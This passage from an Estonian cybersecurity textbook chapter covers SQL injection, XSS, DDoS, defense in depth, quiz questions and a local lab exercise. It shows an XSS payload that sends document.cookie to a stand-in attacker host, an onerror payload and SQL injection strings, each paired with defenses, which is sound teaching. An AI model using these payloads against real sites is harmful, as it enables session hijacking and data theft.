- Ülakomade „puhastamine“ (`addslashes()`, `str_replace()`) ei ole lahendus. Sellest saab mööda, näiteks numbriväljas pole ülakoma vajagi: `WHERE id = 1 OR 1=1`.
- PDO-s (*PHP Data Objects*) lülita päringute emuleerimine välja (`PDO::ATTR_EMULATE_PREPARES => false`). Siis eraldab päringu ja väärtuse andmebaasiserver, mitte PHP.
- Parameetriks saab panna ainult väärtusi, mitte tabeli- ega veerunimesid. Kui kasutaja valib näiteks sorteerimisveeru, kontrolli valikut lubatud nimede loendi vastu.
- Lisakaitsena kasutab rakendus andmebaasikontot, millel on ainult vajalikud õigused (ei saa näiteks tabeleid kustutada).

#### XSS

**XSS** (*cross-site scripting*) on sama viga veebilehel. SQL-süsti korral muutub sisend andmebaasi jaoks käsuks, XSS-i korral brauseri jaoks HTML-iks (*HyperText Markup Language*) ja JavaScriptiks. Skript ei käivitu ründaja, vaid **teise kasutaja** brauseris ja töötab lehe nimel: see näeb lehe sisu ja küpsiseid ning saab teha toiminguid kasutaja nimel.

> 🖱️ **Proovi ise:** [interaktiivne näide](https://valdonolvak.github.io/Operatsioonis-steemi-ja-k-berturbe-alused/interaktiivne/24-sql-syst-ja-xss.html#xss). Kirjuta kommentaar ja vaata, mida brauser sellest teeb.
>
> 🎬 **Vaata animatsiooni:** [rünne samm-sammult](https://valdonolvak.github.io/Operatsioonis-steemi-ja-k-berturbe-alused/interaktiivne/24-animatsioon.html#xss). Jälgi, kuidas kommentaar salvestatakse, käivitub ohvri brauseris ja saadab tema küpsise ründaja serverisse.

Vaatame jälle samm-sammult. Kommentaaride leht näitab kommentaare nii:

```php
// OHTLIK: kommentaar kleebitakse HTML-i sisse
echo "<p>" . $kommentaar . "</p>";
```

Brauser ei tea, milline osa HTML-ist tuli programmeerijalt ja milline kommentaari kirjutajalt. HTML-is tähistab `<` sildi algust. Kui kommentaaris on `<`, alustab see uut silti.

| Kommentaar | Brauser saab | Mis juhtub |
| --- | --- | --- |
| `Tore artikkel!` | `<p>Tore artikkel!</p>` | tavaline tekst |
| `<b>väga</b> tore` | `<p><b>väga</b> tore</p>` | „väga“ on paksus kirjas: sisend muutis lehe struktuuri; skripti pole, aga auk on olemas |
| `<script>fetch('https://ryndaja.ee/?c='+document.cookie)</script>` | `<p><script>…</script></p>` | iga lugeja brauser saadab oma seansiküpsise ründaja serverisse |
| `<img src=x onerror=alert(1)>` | `<p><img src=x onerror=alert(1)></p>` | pilti ei leita ja `onerror` käivitab skripti; sõna `script` pole vajagi, seega sõnade keelamine ei aita |

Seansiküpsisega saab ründaja ohvri kontosse siseneda ilma parooli ja MFA-ta, sest ohver on juba sisse loginud.

XSS-i liigid:

- **salvestatud XSS** – pahatahtlik tekst salvestatakse andmebaasi (kommentaar, profiilinimi) ja käivitub kõigil vaatajatel;
- **peegeldatud XSS** – skript on lingis (`?otsing=<script>…`) ja käivitub ainult sellel, kes lingile klõpsab;
- **DOM-põhine XSS (DOM – *Document Object Model*)** – viga on lehe enda JavaScriptis, mis kirjutab URL-i osa lehele.

Lahendus on **väljundi kodeerimine**: enne HTML-i panemist muudetakse erimärgid HTML-olemiteks.

```php
// TURVALINE: erimärgid kodeeritakse enne väljastamist
echo "<p>" . htmlspecialchars($kommentaar, ENT_QUOTES, 'UTF-8') . "</p>";
```

| Märk | Muutub |
| --- | --- |
| `<` ja `>` | `&lt;` ja `&gt;` |
| `"` ja `'` | `&quot;` ja `&#039;` |
| `&` | `&amp;` |

Kommentaar `<script>…` jõuab brauserisse kujul `&lt;script&gt;…`. Brauser näitab ekraanil märke `<script>`, kuid ei loe neid sildina. Põhimõte on sama mis parameetritega päringul: sisend jääb andmeks.

- Kodeeri **väljastamisel**, mitte salvestamisel. Andmebaasis hoitakse algne tekst, sest sama teksti võidakse näidata HTML-is, JSON-is (*JavaScript Object Notation*) või e-kirjas ja igaüks vajab oma kodeerimist.
- Kodeerimine sõltub kohast. `htmlspecialchars()` kaitseb HTML-i teksti ja jutumärkides atribuudi väärtust, kuid mitte lingi aadressi: `<a href="javascript:alert(1)">` ei sisalda ühtki kodeeritavat märki. Kasutaja antud URL-i puhul kontrolli, et see algab `https://`-ga. Kasutaja andmeid ära kirjuta `<script>`-ploki sisse.
- JavaScriptis kasuta `element.textContent = tekst`, mitte `innerHTML`. `innerHTML` on DOM-põhise XSS-i levinuim põhjus.

**Lisakaitsed:** turvalised raamistikud ja mallimootorid, mis kodeerivad vaikimisi; **Content Security Policy** (CSP) päis, nt `Content-Security-Policy: script-src 'self'`, mis lubab ainult saidi enda skriptifaile, nii et lehe sisse süstitud `<script>` ja `onerror` ei käivitu; küpsiste lipud `HttpOnly` (JavaScript ei näe küpsist) ja `SameSite`. Veebirakenduste levinumad vead koondab [OWASP Top 10](https://owasp.org/Top10/) ja praktilised juhised [OWASP Cheat Sheet Series](https://cheatsheetseries.owasp.org/).

#### Teenusetõkestamine (DoS ja DDoS)

**Teenusetõkestamine** ründab käideldavust. DoS tuleb ühest allikast, DDoS (distributed) paljudest nakatunud seadmetest ehk botnetist, kuhu kuuluvad sageli kehvasti kaitstud kaamerad ja ruuterid.

| Liik | Kuidas toimib | Näide |
| --- | --- | --- |
| Mahupõhine | täidab võrguühenduse läbilaskevõime | sadu gigabitte UDP-liiklust (UDP – *User Datagram Protocol*) |
| Võimendusrünne | ründaja saadab väikese päringu võltsitud saatja-aadressiga, server saadab ohvrile suure vastuse | DNS- või NTP-võimendus (NTP – *Network Time Protocol*) |
| Protokolli rünne | kurnab ühenduste tabelit | SYN-tulv (SYN – *Synchronize*): palju poolikuid TCP-ühendusi (TCP – *Transmission Control Protocol*) |
| Rakenduskihi rünne | näeb välja nagu tavalised päringud, kuid koormab serverit | tuhanded otsingupäringud sekundis |

**Kaitse:** teenusepakkuja või pilve DDoS-kaitse (mahupõhist rünnet oma tulemüüriga ei peata, sest ühendus ise saab täis), sisuedastusvõrk (CDN – *Content Delivery Network*), päringute piiramine (rate limiting), SYN-küpsised ning plaan, kellele rünnaku ajal helistada.

### 24.8 Kaitse kihtidena

Üksik meede ei peata kõiki ründeid, seetõttu ehitatakse kaitse kihtidena (**defense in depth**). Kui üks kiht läbitakse, peab järgmine ründaja peatama või vähemalt teda märkama.

| Kiht | Meetmed |
| --- | --- |
| Inimesed | teadlikkuskoolitus, õngitsuse harjutused, lihtne teatamine |
| Identiteet | MFA (adminitel õngitsuskindel), vähimad õigused, eraldi adminikontod |
| Seadmed | paikamine, EDR, BitLocker, rakenduste lubamisloend |
| Võrk | tulemüür, segmentimine, VPN, väljuva liikluse kontroll |
| Rakendused | turvaline kood, parameetritega päringud, sõltuvuste uuendamine |
| Andmed | klassifitseerimine, krüpteerimine, võrgust eraldatud varukoopiad |
| Jälgimine ja reageerimine | tsentraalsed logid, hoiatused, harjutatud intsidendiplaan (ptk 22) |

> 🖱️ **Proovi ise:** [paiguta meede õigesse kaitsekihti](https://valdonolvak.github.io/Operatsioonis-steemi-ja-k-berturbe-alused/interaktiivne/24-pohimoisted.html#kaitse).

Tänapäeva lähenemine lisab sellele **eelduse, et rikkumine on juba toimunud** (assume breach) ja **nullusalduse** (zero trust): ühtki seadet ega kasutajat ei usaldata ainult seetõttu, et ta on sisevõrgus. Iga päring kontrollitakse identiteedi, seadme seisundi ja konteksti alusel. Iga kihi praktilised meetmed on lisamaterjalis "Küberhügieeni 12 põhimõtet".

### Kokkuvõte

- Infoturve kaitseb konfidentsiaalsust, terviklust ja käideldavust. Risk on tõenäosus korda mõju ja meede vähendab üht neist.
- CVE tähistab nõrkust, CVSS hindab selle tehnilist raskust. Tegelik risk sõltub sellest, kus süsteem on ja kas nõrkust päriselt kasutatakse.
- Ründevektor on ründaja esimene sissepääs. Levinumad on õngitsus, paroolirünnakud, paikamata servaseadmed ja vale seadistus.
- Kill Chain ja MITRE ATT&CK kirjeldavad ründe käiku. Kaitsjal piisab ühe etapi katkestamisest.
- SQL-süst ja XSS tekivad, kui sisend muutub käsu osaks. Lahendus on parameetrid ja väljundi kodeerimine.
- Kaitse ehitatakse kihtidena ja eeldusega, et mõni kiht võidakse läbida.

### Kontrollküsimused

> 🧪 **Interaktiivne test:** [kontrolli oma teadmisi](https://valdonolvak.github.io/Operatsioonis-steemi-ja-k-berturbe-alused/interaktiivne/24-test.html). Test koosneb 25 valikvastusega küsimusest. Iga vastuse järel näed selgitust ning lõpus saad valesti vastatud küsimusi korrata.

1. Too näide rünnetest, mis rikuvad konfidentsiaalsust, terviklust ja käideldavust.
2. Too näide olukorrast, kus konfidentsiaalsus ja käideldavus on vastuolus.
3. Mis vahe on ohul, nõrkusel, ekspluidil ja riskil? Selgita oma näite abil.
4. Kas MFA lisamine vähendab riski tõenäosust või mõju? Aga varukoopia?
5. Mis on nullpäevane nõrkus ja miks kasutavad ründajad sagedamini juba paigatud nõrkusi?
6. Miks ei ole CVSS-skoor sama mis risk sinu organisatsioonis? Mis on KEV-loetelu?
7. Mis on ründepind? Nimeta viis viisi selle vähendamiseks.
8. Mis vahe on paroolipihustamisel ja volituste täitmisel? Miks kontolukustus pihustamise vastu ei aita?
9. Nimeta Cyber Kill Chaini seitse etappi ja iga etapi kohta üks kaitsemeede.
10. Miks aitab FIDO2-turvavõti õngitsuse vastu paremini kui SMS-kood?
11. Kuidas tekib SQL-süst ja miks parameetritega päring selle välistab?
12. Miks ei saa mahupõhist DDoS-rünnet peatada oma tulemüüriga?
13. Kuidas tekib XSS ja miks `htmlspecialchars()` selle välistab? Miks ei aita sõna `<script>` keelamine?

### Valikküsimused

1. Milline turvaomadus on rikutud, kui ründaja muudab märkamatult pangaülekande summat? a) konfidentsiaalsus b) terviklus c) käideldavus d) anonüümsus
2. Mis on nõrkus (vulnerability)? a) ründaja b) varukoopia c) süsteemi viga või puudus, mida saab ära kasutada d) turvapoliitika
3. Mis on Cyber Kill Chaini esimene etapp? a) luure b) paigaldamine c) ärakasutamine d) juhtimiskanal
4. Mis kaitseb SQL-süsti eest kõige paremini? a) pikem parool b) tulemüür c) HTTPS d) parameetritega päringud
5. Mis aitab kõige paremini õngitsuse ja MFA-väsitamise vastu? a) SMS-kood b) turvaküsimus c) FIDO2-turvavõti või pääsuvõti d) pikem parool
6. Mis kaitseb salvestatud XSS-i eest kõige paremini? a) parameetritega päringud b) väljundi kodeerimine c) HTTPS d) tugev parool

### Praktiline ülesanne

**Ründepinna kaardistamine, domeeni e-postikaitse ja SQL-süst oma masinas.** Tee ülesanne oma õppe-VM-is või WSL-is (*Windows Subsystem for Linux*, ptk 20.5). Skanni ainult oma masinat: võõraste süsteemide skaneerimine ilma loata võib olla seadusevastane.

1. Windowsi kuulavad pordid (PowerShell):

```powershell
Get-NetTCPConnection -State Listen | Sort-Object LocalPort |
  Select-Object LocalAddress, LocalPort, OwningProcess,
    @{n='Protsess'; e={(Get-Process -Id $_.OwningProcess).ProcessName}}
```

Pane tähele veergu `LocalAddress`: `127.0.0.1` tähendab, et teenus on kättesaadav ainult samast masinast, `0.0.0.0` või `::` tähendab, et kõigist võrkudest.

2. Linuxi poolel (WSL Ubuntu või Kali):

```bash
sudo apt update && sudo apt install -y nmap python3 dnsutils
ss -tulpn                    # millised teenused kuulavad
sudo nmap -sV localhost      # mida näeb väljastpoolt tulija
```

3. Kontrolli, kas domeenid on kaitstud võltsitud saatjaga kirjade eest:

```bash
dig +short TXT ria.ee | grep spf
dig +short TXT _dmarc.ria.ee
dig +short TXT _dmarc.minu-kool.ee   # asenda oma kooli domeeniga
```

DMARC-kirjes näitab `p=reject`, et võltskirjad lükatakse tagasi, `p=quarantine`, et need pannakse rämpsposti, ja `p=none`, et neid ainult raporteeritakse.

4. SQL-süsti näide. Salvesta fail `sqlsyst.py` ja käivita `python3 sqlsyst.py`:

```python
import sqlite3
db = sqlite3.connect(":memory:")
db.execute("CREATE TABLE users(name TEXT, secret TEXT)")
db.executemany("INSERT INTO users VALUES (?, ?)", [("mari", "kass123"), ("jaan", "koer456")])

sisend = "' OR '1'='1"
ohtlik = f"SELECT * FROM users WHERE name = '{sisend}'"
print("Ohtlik päring:", ohtlik)
print("Tulemus:", db.execute(ohtlik).fetchall())
print("Parameetriga:", db.execute("SELECT * FROM users WHERE name = ?", (sisend,)).fetchall())
```

Vasta: mitu porti kuulab Windowsis ja mitu WSL-is? Milline teenus on mõttetu ja kuidas selle sulged? Milline DMARC-poliitika on sinu kooli domeenil? Miks tagastas parameetriga päring tühja nimekirja?

### Iseseisvad ülesanded

**1. Intsidendi analüüs.** Vali üks avalikult kirjeldatud intsident viimase viie aasta seest (nt RIA (Riigi Infosüsteemi Amet) küberturvalisuse aastaraamatust või rahvusvahelisest uudisest). Kirjelda rünnet Kill Chaini seitsme etapi kaupa ja seo vähemalt kolm sammu MITRE ATT&CK tehnikaga. **Esita:** tabel (etapp, mis juhtus, ATT&CK tehnika, meede, mis oleks sammu katkestanud).

**2. Ohtude ja riskide tabel.** Vali oma kool, töökoht või kodu. Nimeta viis vara, iga vara kohta oht ja nõrkus ning hinda tõenäosust ja mõju skaalal 1–3. **Esita:** riskitabel, kolme suurima riski kohta üks meede ja selgitus, kas see vähendab tõenäosust või mõju.

**3. Nõrkuse uurimine.** Leia CISA KEV-loetelust üks viimase aasta nõrkus. **Esita:** CVE-tunnus, toode, CVSS-hinne, mida ründaja selle abil teha saab ja kuidas administraator peaks reageerima.

### Viited

- Nolvak, V. [Peamised küberohud: teooria, ründevektorid ja praktika](https://github.com/valdonolvak/kyberturvalisus/blob/main/K%C3%BCberturbe_alused/Peamised%20k%C3%BCberohud%20teooria%2C%20r%C3%BCndevektorid%20ja%20praktika.md) ja [Küberhügieeni 12 põhimõtet](https://github.com/valdonolvak/kyberturvalisus/blob/main/K%C3%BCberh%C3%BCgieeni%2012%20p%C3%B5him%C3%B5tet%20%E2%80%93%20%C3%B5ppematerjal%20n%C3%A4idete%20ja%20anal%C3%BC%C3%BCsiga.md). GitHub.
- Lockheed Martin. [The Cyber Kill Chain](https://www.lockheedmartin.com/en-us/capabilities/cyber/cyber-kill-chain.html).
- MITRE. [ATT&CK](https://attack.mitre.org/).
- FIRST. [Common Vulnerability Scoring System](https://www.first.org/cvss/).
- CISA. [Known Exploited Vulnerabilities Catalog](https://www.cisa.gov/known-exploited-vulnerabilities-catalog).
- OWASP. [Top 10](https://owasp.org/Top10/) ja [Cheat Sheet Series](https://cheatsheetseries.owasp.org/).
- NIST. [Cybersecurity Framework 2.0](https://www.nist.gov/cyberframework) (2024).
- Riigi Infosüsteemi Amet. [Küberturvalisuse aastaraamat](https://www.ria.ee/).

> 📝 **Test:** selle peatüki Google Formsi test luuakse skriptiga [`google-forms/looVormid.gs`](../google-forms/looVormid.gs).

---

[← 23. UUS: Windows, Linux ja macOS võrdluses](23-windows-linux-macos.md) · [Sisukord](../README.md) · [25. UUS: Krüptograafia ajalugu ja põhimõisted →](25-kruptograafia-ajalugu.md)
